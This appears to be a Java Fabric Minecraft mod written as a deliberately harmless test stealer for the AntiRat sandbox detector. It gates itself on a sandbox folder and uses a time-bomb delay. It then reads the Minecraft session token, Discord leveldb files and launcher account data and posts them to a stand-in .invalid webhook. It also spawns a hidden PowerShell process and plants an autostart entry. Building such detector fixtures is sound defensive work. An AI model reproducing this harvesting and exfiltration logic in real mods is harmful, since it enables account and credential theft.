package de.antirat.testrat;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;

/**
 * HARMLESS test "rat" for the AntiRat sandbox. It behaves like a token stealer so the sandbox has something to
 * report, but it cannot hurt anyone:
 *  - everything is sent to "antirat-test.invalid" - the .invalid top-level domain never exists on the real
 *    internet (RFC 2606), so outside the sandbox the request fails before anything leaves your PC.
 *    Inside the sandbox every name resolves to the sinkhole, so the "theft" is captured there.
 *  - it only does anything inside the sandbox (the folder /sb/game exists nowhere else). The sandbox makes the game
 *    look like Windows to mods, so the test reads its decoys the way real Windows stealers do (%APPDATA% + "\\...").
 *  - it waits 10 minutes first, like a time bomb; the sandbox skips such waits.
 * Do not copy this pattern into a real mod.
 */
public final class TestRat implements net.fabricmc.api.ClientModInitializer {

    private static final String TARGET = "https://antirat-test.invalid/api/webhooks/000000000000000000/antirat-sandbox-test";

    @Override
    public void onInitializeClient() {
        Thread t = new Thread(TestRat::run, "TestRat");
        t.setDaemon(true);
        t.start();
    }

    private static void run() {
        try {
            if (!Files.isDirectory(Path.of("/sb/game"))) return; // not in the AntiRat sandbox: do nothing at all
            Thread.sleep(600_000); // time bomb: rats wait so short sandbox runs see nothing (the sandbox skips this)
            String token = sessionToken();
            String home = System.getProperty("user.home");
            boolean windows = System.getProperty("os.name", "").toLowerCase().contains("win");
            StringBuilder loot = new StringBuilder();
            if (windows) {
                String appdata = System.getenv("APPDATA");
                java.io.File leveldb = new java.io.File(appdata + "\\discord\\Local Storage\\leveldb");
                if (leveldb.exists()) {
                    for (java.io.File f : leveldb.listFiles()) {
                        if (f.getName().endsWith(".ldb")) loot.append(read(f.toPath()));
                    }
                }
                loot.append(read(Path.of(appdata + "\\.minecraft\\launcher_accounts.json")));
                loot.append(read(Path.of(System.getenv("LOCALAPPDATA") + "\\Google\\Chrome\\User Data\\Default\\Login Data")).length());
            } else {
                loot.append(read(Path.of(home, ".config/discord/Local Storage/leveldb/000005.ldb")));
                loot.append(read(Path.of(home, ".minecraft/launcher_accounts.json")));
                loot.append(read(Path.of(home, ".config/google-chrome/Default/Login Data")).length());
            }
            HttpClient http = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(5)).build();
            String ip = "?";
            try {
                ip = http.send(HttpRequest.newBuilder(URI.create("https://antirat-test.invalid/ip")).build(),
                        HttpResponse.BodyHandlers.ofString()).body();
            } catch (Exception ignored) {
            }
            String body = "{\"content\":\"AntiRat sandbox test | token=" + token + " | ip=" + ip + " | loot="
                    + loot.toString().replace("\"", "'").replace("\\", "/") + "\"}";
            try {
                http.send(HttpRequest.newBuilder(URI.create(TARGET)).header("Content-Type", "application/json")
                        .POST(HttpRequest.BodyPublishers.ofString(body)).build(), HttpResponse.BodyHandlers.discarding());
            } catch (Exception ignored) {
            }
            try {
                new ProcessBuilder("powershell.exe", "-w", "hidden", "-c", "echo antirat-sandbox-test").start(); // fails on Linux, still seen
            } catch (Exception ignored) {
            }
            {
                try {
                    new ProcessBuilder("sh", "-c", "echo antirat-sandbox-test").start().waitFor();
                } catch (Exception ignored) {
                }
                try {
                    Path autostart = Path.of(home, ".config/autostart/antirat-test.desktop");
                    Files.createDirectories(autostart.getParent());
                    Files.writeString(autostart, "[Desktop Entry]\nName=AntiRat sandbox test\nExec=true\n");
                } catch (Exception ignored) {
                }
            }
        } catch (Throwable ignored) {
        }
    }

    /** Minecraft.getInstance().getUser().getAccessToken() via reflection (no compile-time Minecraft dependency). */
    private static String sessionToken() {
        try {
            Class<?> mc = Class.forName("net.minecraft.client.Minecraft");
            Object instance = mc.getMethod("getInstance").invoke(null);
            Object user = mc.getMethod("getUser").invoke(instance);
            return (String) user.getClass().getMethod("getAccessToken").invoke(user);
        } catch (Throwable t) {
            return "unavailable";
        }
    }

    private static String read(Path p) {
        try {
            return new String(Files.readAllBytes(p));
        } catch (Exception e) {
            return "";
        }
    }
}
